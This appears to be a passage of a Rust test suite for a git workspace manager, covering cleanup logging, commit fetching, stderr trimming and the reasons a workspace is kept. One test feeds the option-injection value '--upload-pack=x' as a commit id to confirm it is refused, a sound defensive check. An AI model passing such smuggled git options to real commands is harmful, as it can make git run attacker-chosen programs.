            rows.iter().map(|row| row.state).collect::<Vec<_>>(),
            [CleanupState::Waiting, CleanupState::Failed]
        );
        rows
    }

    #[tokio::test]
    async fn a_row_whose_folder_is_still_there_is_left_as_it_is() {
        let setup = Setup::new();
        let before = a_waiting_and_a_failed_row(&setup);

        setup.workspaces.settle_cleanups().await;

        assert_eq!(rows(&setup), before);
    }

    #[tokio::test]
    async fn a_row_whose_folder_cannot_be_looked_at_is_left_as_it_is() {
        let setup = Setup::new();
        let before = a_waiting_and_a_failed_row(&setup);
        let folder = aside(&setup, before[0].folder.unwrap());
        let removing = folder.parent().unwrap();

        chmod(removing, 0o000);
        let looked = std::fs::symlink_metadata(&folder).map_err(|error| error.kind());
        setup.workspaces.settle_cleanups().await;
        chmod(removing, 0o755);

        assert_eq!(looked.err(), Some(std::io::ErrorKind::PermissionDenied));
        assert_eq!(rows(&setup), before);
    }

    #[tokio::test]
    async fn an_error_this_build_does_not_know_is_logged_by_its_kind_alone() {
        let mut setup = Setup::new();
        with_mounts(
            &mut setup,
            Arc::new(|_| {
                let why = "/some/path: denied";
                Err(std::io::Error::new(
                    std::io::ErrorKind::PermissionDenied,
                    why,
                ))
            }),
        );
        put_aside(&setup, WorkspaceId::random());

        By::Tidy.settles(&setup.workspaces).await;
        until(|| {
            rows(&setup)
                .iter()
                .any(|row| row.state == CleanupState::Failed)
        })
        .await;

        assert_eq!(rows(&setup)[0].error.as_deref(), Some("Permission denied"));
    }

    #[tokio::test]
    async fn a_failed_row_stays_failed_while_it_is_tried_again() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        let (mounted, wait) = (AtomicBool::new(true), paused.mounts());
        with_mounts(
            &mut setup,
            Arc::new(move |folder| {
                if mounted.swap(false, Ordering::SeqCst) {
                    return Ok(Some(folder.join("data")));
                }
                wait(folder)
            }),
        );
        put_aside(&setup, WorkspaceId::random());

        By::Tidy.settles(&setup.workspaces).await;
        until(|| rows(&setup)[0].state == CleanupState::Failed).await;
        let failed = rows(&setup).remove(0);
        assert_eq!((failed.tries, failed.bytes, failed.ended), (1, None, None));
        assert_eq!(failed.error.as_deref(), Some("Is a mount point"));

        until(|| super::settling::nothing_is_being_deleted(&setup)).await;
        By::Tidy.settles(&setup.workspaces).await;
        paused.reached(1).await;
        assert_eq!(rows(&setup), std::slice::from_ref(&failed));

        By::Tidy.settles(&setup.workspaces).await;
        assert_eq!(
            rows(&setup),
            std::slice::from_ref(&failed),
            "a skipped folder counted"
        );

        paused.go();
        let done = only(&setup).await;
        assert_eq!((done.id, done.tries), (failed.id, 1));
        assert!(done.bytes.is_some());
    }

    #[tokio::test]
    async fn the_first_size_is_kept_through_later_tries() {
        let setup = Setup::new();
        let size = written(
            &put_aside(&setup, WorkspaceId::random()).join("old.txt"),
            70_000,
        );
        chmod(&removing(&setup), 0o555);

        for tries in 1..=2 {
            By::Tidy.settles(&setup.workspaces).await;
            until(|| {
                rows(&setup)[0].tries == tries && super::settling::nothing_is_being_deleted(&setup)
            })
            .await;
            let row = rows(&setup).remove(0);
            assert_eq!(row.state, CleanupState::Failed);
            assert_eq!(row.bytes, Some(size));
            assert_eq!(row.error.as_deref(), Some("Permission denied"));
        }

        chmod(&removing(&setup), 0o755);
        By::Tidy.settles(&setup.workspaces).await;
        let row = only(&setup).await;
        assert_eq!((row.bytes, row.tries), (Some(size), 2));
    }

    #[tokio::test]
    async fn a_store_that_cannot_be_written_still_lets_the_folder_go() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "unlogged").await;
            archive_stopped(&setup, id, StoppedAfter::TheRecord).await;
            setup.store.lock().unwrap().refuse_writes(true);
            let logs = Logged::default();
            let _guard = logs.capture();

            by.settles(&setup.workspaces).await;
            emptied(&removing(&setup)).await;

            setup.store.lock().unwrap().refuse_writes(false);
            assert_eq!(rows(&setup), []);
            let text = logs.text();
            let warned = text.lines().any(|line| {
                line.contains("WARN") && line.contains("a cleanup could not be logged")
            });
            assert!(warned, "{by:?}: {text}");
        }
    }

    #[tokio::test]
    async fn a_store_that_stops_being_written_part_way_leaves_the_end_to_the_next_tidy() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        with_mounts(&mut setup, paused.mounts());
        put_aside(&setup, WorkspaceId::random());
        By::Tidy.settles(&setup.workspaces).await;
        paused.reached(1).await;
        setup.store.lock().unwrap().refuse_writes(true);

        paused.go();
        emptied(&removing(&setup)).await;
        until(|| super::settling::nothing_is_being_deleted(&setup)).await;
        setup.store.lock().unwrap().refuse_writes(false);
        assert_eq!(rows(&setup)[0].state, CleanupState::Waiting);

        By::Tidy.settles(&setup.workspaces).await;
        let row = only(&setup).await;
        assert_eq!((row.bytes, row.tries), (None, 0));
    }

    #[tokio::test]
    async fn a_log_that_cannot_be_read_or_pruned_is_not_warned_of_as_a_missing_row() {
        let setup = Setup::new();
        started(&setup, WorkspaceId::random());
        rusqlite::Connection::open(setup.data.path().join("foundry.db"))
            .unwrap()
            .execute("UPDATE cleanups SET folder = 'unreadable'", [])
            .unwrap();
        setup.store.lock().unwrap().refuse_writes(true);
        let logs = Logged::default();
        let _guard = logs.capture();

        setup.workspaces.settle_cleanups().await;

        let text = logs.text();
        assert!(text.contains("the cleanup log could not be read"), "{text}");
        assert!(text.contains("old cleanups could not be deleted"), "{text}");
        assert!(!text.contains("could not be logged"), "{text}");
    }

    #[tokio::test]
    async fn a_done_row_goes_90_days_after_it_ended() {
        let setup = Setup::new();
        let now = unix_now();
        {
            let mut store = setup.store.lock().unwrap();
            for days in [91, 90, 89] {
                let ended = now - days * DAY;
                store
                    .record_cleanup_in_place(ended - DAY, ended, &by_hand())
                    .unwrap();
            }
        }

        By::Tidy.settles(&setup.workspaces).await;

        let kept: Vec<_> = rows(&setup).into_iter().map(|row| row.ended).collect();
        assert_eq!(kept, [Some(now - 89 * DAY)]);
    }
}

mod review_base_fetch {
    use super::*;

    fn held(setup: &Setup, project: ProjectId, sha: &str) -> bool {
        Command::new("git")
            .arg("--git-dir")
            .arg(setup.clone_of(project))
            .args(["cat-file", "-e", &format!("{sha}^{{commit}}")])
            .status()
            .unwrap()
            .success()
    }

    fn fetches(setup: &Setup) -> usize {
        setup
            .git_calls()
            .iter()
            .filter(|(_, _, args, ..)| {
                args.split_whitespace()
                    .any(|word| word == "fetch" || word == "ls-remote")
            })
            .count()
    }

    #[tokio::test]
    async fn a_commit_the_clone_holds_is_not_fetched() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "x").await;
        let sha = setup.remote_at(&remote, "refs/heads/main");
        let (generation, calls) = (setup.workspaces.fetches_of(remote.project), fetches(&setup));

        setup
            .workspaces
            .fetch_unless_held(remote.project, &sha)
            .await
            .unwrap();

        assert_eq!(setup.workspaces.fetches_of(remote.project), generation);
        assert_eq!(fetches(&setup), calls, "{:#?}", setup.git_calls());
    }

    #[tokio::test]
    async fn a_commit_the_clone_lacks_is_fetched_once_and_recorded() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "x").await;
        remote.push("main", &[("NEW.md", "new\n")]);
        let sha = setup.remote_at(&remote, "refs/heads/main");
        assert!(!held(&setup, remote.project, &sha));
        let (generation, calls) = (setup.workspaces.fetches_of(remote.project), fetches(&setup));

        setup
            .workspaces
            .fetch_unless_held(remote.project, &sha)
            .await
            .unwrap();

        assert!(held(&setup, remote.project, &sha));
        assert_eq!(setup.workspaces.fetches_of(remote.project), generation + 1);
        assert_eq!(fetches(&setup), calls + 1, "{:#?}", setup.git_calls());
    }

    #[tokio::test]
    async fn a_missing_commit_is_fetched_with_the_factory_login_and_only_the_fetch_repo_sees_the_token()
     {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.factory_on(remote.project, "rawphp");
        setup.create(&remote, "main", "x").await;
        remote.push("main", &[("NEW.md", "new\n")]);
        let sha = setup.remote_at(&remote, "refs/heads/main");
        let before = setup.git_calls().len();

        setup
            .workspaces
            .fetch_unless_held(remote.project, &sha)
            .await
            .unwrap();

        assert!(held(&setup, remote.project, &sha));
        let data = std::fs::canonicalize(setup.data.path()).unwrap();
        let calls = setup.git_calls().split_off(before);
        let with: Vec<_> = calls.iter().filter(|(token, ..)| *token).collect();
        assert!(!with.is_empty(), "{calls:#?}");
        assert!(
            with.iter()
                .all(|(_, dir, args, ..)| dir.starts_with(data.join("fetches"))
                    && !args.contains(TOKEN)),
            "{calls:#?}"
        );
    }

    #[tokio::test]
    async fn a_commit_the_remote_lacks_too_is_an_unknown_commit_after_one_fetch() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "x").await;
        let sha = "1234567890abcdef1234567890abcdef12345678";
        let calls = fetches(&setup);

        let err = setup
            .workspaces
            .fetch_unless_held(remote.project, sha)
            .await
            .unwrap_err();

        assert!(
            matches!(&err, WorkspaceError::UnknownCommitId(missing) if missing == sha),
            "{err}"
        );
        assert_eq!(fetches(&setup), calls + 1, "{:#?}", setup.git_calls());
    }

    #[tokio::test]
    async fn what_is_not_a_full_commit_id_is_refused_with_no_git() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "x").await;
        let before = setup.git_calls().len();

        let err = setup
            .workspaces
            .fetch_unless_held(remote.project, "--upload-pack=x")
            .await
            .unwrap_err();

        assert!(matches!(err, WorkspaceError::NotACommitId(_)), "{err}");
        assert_eq!(setup.git_calls().len(), before);
    }

    fn waiting_git(marks: &Path) -> PathBuf {
        use std::os::unix::fs::PermissionsExt as _;
        let real = Command::new("sh")
            .args(["-c", "command -v git"])
            .output()
            .unwrap();
        let real = String::from_utf8(real.stdout).unwrap();
        let script = marks.join("waiting-git.sh");
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\ncase \"$*\" in *\"fetch --quiet --no-prune origin\"*)\n\
                 : > '{started}'\nwhile [ ! -e '{release}' ]; do sleep 0.05; done\n;;\nesac\n\
                 exec '{real}' \"$@\"\n",
                started = marks.join("started").display(),
                release = marks.join("release").display(),
                real = real.trim(),
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        script
    }

    #[tokio::test]
    async fn a_fetch_whose_caller_is_stopped_runs_to_its_end() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "x").await;
        remote.push("main", &[("NEW.md", "new\n")]);
        let sha = setup.remote_at(&remote, "refs/heads/main");
        let marks = setup.remotes.path().to_path_buf();
        let workspaces = Arc::new(
            setup
                .workspaces_as(setup.me, setup.store.clone())
                .with_git(&waiting_git(&marks)),
        );
        let project = remote.project;
        let caller = tokio::spawn({
            let workspaces = workspaces.clone();
            let sha = sha.clone();
            async move { workspaces.fetch_unless_held(project, &sha).await }
        });
        let deadline = Instant::now() + WAIT;
        while !marks.join("started").exists() {
            assert!(Instant::now() < deadline, "the fetch never started");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }

        caller.abort();
        assert!(caller.await.unwrap_err().is_cancelled());
        let lock = workspaces.inner.lock(project);
        assert!(
            lock.try_lock().is_err(),
            "the project lock was freed while git still ran"
        );
        std::fs::write(marks.join("release"), "").unwrap();

        let deadline = Instant::now() + WAIT;
        while !held(&setup, project, &sha) {
            assert!(
                Instant::now() < deadline,
                "the fetch was stopped with its caller"
            );
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
    }
}

mod stderr_tail {
    use super::*;

    #[test]
    fn a_long_stderr_keeps_its_last_bytes_on_a_char_boundary_ending_with_its_last_line() {
        let first = "warning: the first line";
        let last = "fatal: the step went wrong";
        let mut text = format!("{first}\n");
        text.push('é');
        text.push_str(&"x".repeat(STDERR_TAIL - last.len() - 4));
        text.push_str(&format!("\n  {last}  \n\n"));
        assert!(text.len() > STDERR_TAIL);

        let tail = stderr_tail(&text);

        assert!(tail.ends_with(last), "{tail:?}");
        assert!(tail.starts_with('x'), "{tail:?}");
        assert!(tail.len() <= STDERR_TAIL, "{}", tail.len());
        assert!(!tail.contains(first), "{tail:?}");
        assert!(!tail.contains('\u{fffd}'), "{tail:?}");
    }

    #[test]
    fn short_stderr_keeps_every_line_joined() {
        assert_eq!(
            stderr_tail("\n  warning: first \n\nfatal: last\n"),
            "warning: first / fatal: last"
        );
        assert_eq!(stderr_tail(" \n"), "");
    }
}

mod why_a_workspace_is_here {
    use super::widened_archive::{Widening, moved_on_elsewhere, pr};
    use super::*;
    use crate::workspaces::tidy::{Here, MERGED_QUIET_FOR, Tidy, UNSHIPPED_QUIET_FOR};

    const UNREAD: &str = "Kept: its pull request could not be read";
    const OPEN: &str = "Kept: pull request open";
    const NOT_ALL_PUSHED: &str = "Kept: merged, but not all of it is pushed";
    const NONE_MERGED: &str = "Kept: no merged pull request";

    async fn here(t: &Widening, tidy: &Tidy, id: WorkspaceId) -> Here {
        tidy.workspaces
            .why_here(t.factory.clone())
            .await
            .unwrap()
            .into_iter()
            .find(|here| here.id == id)
            .expect("a live workspace is missing")
    }

    async fn why(t: &Widening, tidy: &Tidy, id: WorkspaceId) -> String {
        here(t, tidy, id).await.reason
    }

    #[tokio::test]
    async fn a_workspace_no_tidy_has_judged_is_quiet() {
        let t = Widening::new();
        let (id, _) = t.unshipped("fresh").await;
        let mut tidy = t.tidy("[]");

        let before = here(&t, &tidy, id).await;
        assert_eq!(before.reason, "Quiet");
        assert_eq!(before.project, t.remote.project);
        assert_eq!(before.name, "fresh");
        assert!(!before.in_use);

        t.quiet(&mut tidy, MERGED_QUIET_FOR - Duration::from_secs(1))
            .await;
        assert_eq!(why(&t, &tidy, id).await, "Quiet");
    }

    #[tokio::test]
    async fn a_factory_workspace_says_the_factory_archives_it_even_in_use() {
        let t = Widening::new();
        let checkout = Checkout::NewBranch {
            base: "main".into(),
            branch: None,
        };
        let id = t
            .setup
            .make(
                &t.remote,
                "built",
                checkout,
                Provision::Own,
                tag(t.remote.project, "o__r__1__1"),
            )
            .await
            .unwrap();
        let worktree = t.setup.workspaces.worktree(id).await.unwrap();
        t.setup.sleeper(id, &worktree).await;
        let tidy = t.tidy("[]");

        let here = here(&t, &tidy, id).await;

        assert_eq!(here.reason, "Factory workspace: the factory archives it");
        assert!(here.in_use);
    }

    #[tokio::test]
    async fn a_busy_terminal_is_in_use_whatever_the_last_tidy_said() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("typing").await;
        let mut tidy = t.tidy("[]");
        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &tidy, id).await, NONE_MERGED);

        t.setup.sleeper(id, &worktree).await;

        let here = here(&t, &tidy, id).await;
        assert_eq!(here.reason, "In use");
        assert!(here.in_use);
    }

    #[tokio::test]
    async fn a_terminal_whose_session_is_at_rest_is_not_in_use() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("resting").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        t.session(id, terminal, SessionState::Idle);
        let tidy = t.tidy("[]");

        let here = here(&t, &tidy, id).await;

        assert_eq!(here.reason, "Quiet");
        assert!(!here.in_use);
    }

    #[tokio::test]
    async fn a_workspace_with_no_pull_request_says_none_is_merged() {
        let t = Widening::new();
        let (id, _, head) = t.pushed("no request").await;
        let mut tidy = t.tidy("[]");
        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &tidy, id).await, NONE_MERGED);

        let mut closed = t.tidy(&pr("CLOSED", &head));
        t.quiet(&mut closed, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &closed, id).await, NONE_MERGED);
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn an_open_pull_request_keeps_a_workspace() {
        let t = Widening::new();
        let (id, _, head) = t.pushed("in review").await;
        let mut tidy = t.tidy(&pr("OPEN", &head));

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;

        assert_eq!(why(&t, &tidy, id).await, OPEN);
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn an_open_pull_request_found_only_by_the_branchs_name_keeps_a_workspace() {
        let t = Widening::new();
        let (id, _, later) = moved_on_elsewhere(&t, "behind").await;
        let mut tidy = t.tidy(&pr("OPEN", &later));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert_eq!(why(&t, &tidy, id).await, OPEN);
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn an_open_pull_request_found_only_by_name_is_said_from_the_first_quiet_hour() {
        let t = Widening::new();
        let (fresh, _, later) = moved_on_elsewhere(&t, "fresh").await;
        let (worked, worktree, _) = moved_on_elsewhere(&t, "worked").await;
        let terminal = t.exited(worked, &worktree).await;
        t.session(worked, terminal, SessionState::Finished);
        let mut tidy = t.tidy(&pr("OPEN", &later));

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &tidy, fresh).await, OPEN);
        assert_eq!(why(&t, &tidy, worked).await, OPEN);

        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;
        assert_eq!(why(&t, &tidy, worked).await, OPEN);
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn github_not_answering_by_name_stays_out_of_the_sample_while_a_session_has_been_there() {
        let t = Widening::new();
        let (id, worktree, _) = moved_on_elsewhere(&t, "worked").await;
        let terminal = t.exited(id, &worktree).await;
        t.session(id, terminal, SessionState::Finished);
        let mut tidy = t.tidy("not json");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert_eq!(why(&t, &tidy, id).await, UNREAD);
        assert!(t.sampled().is_empty());
        assert!(t.live(id));
    }

    #[tokio::test]
    async fn a_merged_pull_request_with_work_never_pushed_says_so() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("moved on").await;
        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;

        assert_eq!(why(&t, &tidy, id).await, NOT_ALL_PUSHED);
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn an_open_pull_request_comes_before_a_merged_one_not_all_pushed() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("twice").await;
        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
        let merged = pr("MERGED", &head);
        let open = pr("OPEN", &"f".repeat(40));
        let both = format!(
            "[{},{}]",
            merged.trim_matches(['[', ']']),
            open.trim_matches(['[', ']'])
        );
        let mut tidy = t.tidy(&both);

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;

        assert_eq!(why(&t, &tidy, id).await, OPEN);
    }

    #[tokio::test]
    async fn github_not_answering_keeps_a_workspace_from_its_first_quiet_hour() {
        let t = Widening::new();
        let (id, _, _) = t.pushed("unanswered").await;
        let mut tidy = t.tidy("not json");

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &tidy, id).await, UNREAD);
        assert!(t.sampled().is_empty());

        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;
        assert_eq!(why(&t, &tidy, id).await, UNREAD);
        assert_eq!(
            t.sampled()[0].reason,
            WorkspaceError::PullRequestUnknown("unanswered".into()).to_string()
        );
    }

    #[tokio::test]
    async fn a_worktree_git_cannot_read_keeps_a_workspace_from_its_first_quiet_hour() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("unreadable").await;
        let mut tidy = t.tidy("[]");
        tidy.pass().await;
        std::fs::write(worktree.join(".git"), "not a worktree").unwrap();

        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert_eq!(why(&t, &tidy, id).await, UNREAD);
        assert!(t.sampled().is_empty());

        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;
        assert_eq!(why(&t, &tidy, id).await, UNREAD);
        assert_eq!(t.sampled().len(), 1);
    }

    #[tokio::test]
    async fn an_archive_refused_after_a_quiet_day_says_what_the_sample_says() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("holding").await;
        git(
            &worktree,
            &["commit", "-q", "--allow-empty", "-m", "a private subject"],
        );
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        let sampled = t.sampled();
        assert_eq!(sampled.len(), 1);
        let reason = why(&t, &tidy, id).await;
        assert_eq!(reason, format!("Kept: {}", sampled[0].reason));
        assert!(reason.contains("unpushed commits"), "{reason}");
        assert!(!reason.contains("private subject"), "{reason}");
    }

    #[tokio::test]
    async fn a_merged_workspace_held_by_an_ignored_file_names_it_and_stays_out_of_the_sample() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("secrets").await;
        std::fs::write(worktree.join(".env"), "mine").unwrap();
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;

        assert_eq!(
            why(&t, &tidy, id).await,
            "Kept: it holds files git ignores that no tool is known to make again: .env"
        );
        assert!(t.sampled().is_empty());

        std::fs::remove_file(worktree.join(".env")).unwrap();
        tidy.pass().await;
        assert!(!t.live(id));
        assert!(
            tidy.workspaces
                .why_here(t.factory.clone())
                .await
                .unwrap()
                .is_empty()
        );
    }

    #[tokio::test]
    async fn a_merged_workspaces_refusal_is_redacted() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("keyed").await;
        let key = format!("fsk_{}", "k".repeat(43));
        std::fs::write(worktree.join(&key), "mine").unwrap();
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;

        assert_eq!(
            why(&t, &tidy, id).await,
            "Kept: archive refused: uncommitted files ***"
        );
    }

    #[tokio::test]
    async fn a_refusal_naming_many_files_is_cut_as_the_sample_cuts_it() {
        let t = Widening::new();
        let (merged, ignoring, head) = t.pushed("ignoring").await;
        let (unshipped, dirty) = t.unshipped("dirty").await;
        for n in 0..100 {
            let folder = ignoring.join(format!("é{n}"));
            std::fs::create_dir(&folder).unwrap();
            std::fs::write(folder.join(".env"), "mine").unwrap();
            std::fs::write(dirty.join(format!("é{n}.txt")), "mine").unwrap();
        }
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        for (id, starts) in [
            (merged, "Kept: it holds files git ignores"),
            (unshipped, "Kept: archive refused: uncommitted files"),
        ] {
            let reason = why(&t, &tidy, id).await;
            assert!(reason.starts_with(starts), "{reason}");
            assert!(reason.ends_with('…'), "{reason}");
            assert!(reason.len() <= "Kept: ".len() + 240, "{}", reason.len());
        }
        let sampled = t.sampled();
        assert_eq!(sampled.len(), 1);
        assert_eq!(
            why(&t, &tidy, unshipped).await,
            format!("Kept: {}", sampled[0].reason)
        );
    }

    #[tokio::test]
    async fn a_key_that_straddles_the_cut_is_hidden_before_the_refusal_is_cut() {
        let t = Widening::new();
        let (merged, keyed, head) = t.pushed("keyed").await;
        let (unshipped, dirty) = t.unshipped("dirty").await;
        let key = format!("fsk_{}", "k".repeat(43));
        for name in ["a".repeat(185), key.clone(), "z".repeat(60)] {
            std::fs::write(keyed.join(&name), "mine").unwrap();
            std::fs::write(dirty.join(&name), "mine").unwrap();
        }
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        let whole = format!(
            "archive refused: uncommitted files {}, {key}",
            "a".repeat(185)
        );
        let starts = whole.find(&key).unwrap();
        assert!(starts + "fsk_".len() < 237 && 237 < whole.len(), "{starts}");
        for id in [merged, unshipped] {
            let reason = why(&t, &tidy, id).await;
            assert!(
                reason.starts_with(&format!("Kept: {}***", &whole[..starts])),
                "{reason}"
            );
            assert!(reason.ends_with('…'), "{reason}");
            assert!(!reason.contains("fsk_"), "{reason}");
            assert!(reason.len() <= "Kept: ".len() + 240, "{}", reason.len());
        }
        let sampled = t.sampled();
        assert_eq!(sampled.len(), 1);
        assert!(!sampled[0].reason.contains("fsk_"), "{}", sampled[0].reason);
    }

    #[tokio::test]
    async fn a_tidy_that_cannot_read_the_store_leaves_the_last_reasons() {
        let t = Widening::new();
        let (id, _, head) = t.pushed("in review").await;
        let mut tidy = t.tidy(&pr("OPEN", &head));
        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &tidy, id).await, OPEN);

        let db = rusqlite::Connection::open(t.setup.data.path().join("foundry.db")).unwrap();
        db.execute_batch("ALTER TABLE records RENAME TO hidden")
            .unwrap();
        assert!(tidy.workspaces.why_here(t.factory.clone()).await.is_err());
        tidy.pass().await;
        db.execute_batch("ALTER TABLE hidden RENAME TO records")
            .unwrap();

        assert_eq!(why(&t, &tidy, id).await, OPEN);
    }

    #[tokio::test]
    async fn a_reason_lasts_until_the_next_tidy_no_longer_judges_the_workspace() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("back at it").await;
        let mut tidy = t.tidy("[]");
        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;
        assert_eq!(why(&t, &tidy, id).await, NONE_MERGED);

        t.exited(id, &worktree).await;
        assert_eq!(why(&t, &tidy, id).await, NONE_MERGED);
        tidy.pass().await;
        assert_eq!(why(&t, &tidy, id).await, "Quiet");
    }

    #[tokio::test]
    async fn another_machines_workspaces_are_not_answered() {
        let t = Widening::new();
        let (id, _) = t.unshipped("mine").await;
        let mut theirs = t.setup.record(id).unwrap();
        let other = MachineId::random();
        theirs.owner = other;
        theirs.body.id = WorkspaceId::random();
        t.setup
            .store
            .lock()
            .unwrap()
            .apply(&AnyRecord::Workspace(theirs), other)
            .unwrap();
        let tidy = t.tidy("[]");

        let answered = tidy.workspaces.why_here(t.factory.clone()).await.unwrap();

        assert_eq!(answered.iter().map(|h| h.id).collect::<Vec<_>>(), [id]);
    }
}
